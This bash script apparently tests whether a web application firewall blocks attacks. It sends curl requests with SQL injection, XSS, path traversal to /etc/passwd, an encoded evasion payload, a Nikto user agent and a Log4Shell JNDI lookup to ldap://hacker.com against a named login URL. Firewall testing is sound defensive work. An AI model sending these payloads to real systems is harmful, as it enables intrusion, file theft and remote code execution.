#!/bin/bash
TARGET="https://dev.idts.dpc.com.tn/login"
echo -n "1. Normal GET: "
curl -k -s -o /dev/null -w "%{http_code}" $TARGET
echo ""

echo -n "2. SQLi POST: "
curl -k -s -o /dev/null -w "%{http_code}" -X POST $TARGET -H "Content-Type: application/json" -d '{"username": "admin'\'' OR 1=1--"}'
echo ""

echo -n "3. XSS POST: "
curl -k -s -o /dev/null -w "%{http_code}" -X POST $TARGET -H "Content-Type: application/json" -d '{"username": "<script>alert(1)</script>"}'
echo ""

echo -n "4. Path Traversal GET: "
curl -k -s -o /dev/null -w "%{http_code}" "$TARGET?file=../../../../etc/passwd"
echo ""

echo -n "5. Evasion (Double URL Encode XSS): "
curl -k -s -o /dev/null -w "%{http_code}" "$TARGET?user=%253Cscript%253Ealert(1)%253C%252Fscript%253E"
echo ""

echo -n "6. Scanner Bot (Nikto UA): "
curl -k -s -o /dev/null -w "%{http_code}" -H "User-Agent: Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:Port Check)" $TARGET
echo ""

echo -n "7. Zero-Day Entropy: "
curl -k -s -o /dev/null -w "%{http_code}" -X POST $TARGET -H "Content-Type: application/json" -d '{"username": "<>?{}|)(*&^%$#@!;:.,~`][=-+"}'
echo ""

echo -n "8. Log4Shell (Virtual Patch): "
curl -k -s -o /dev/null -w "%{http_code}" -H 'User-Agent: ${jndi:ldap://hacker.com/Exploit}' $TARGET
echo ""
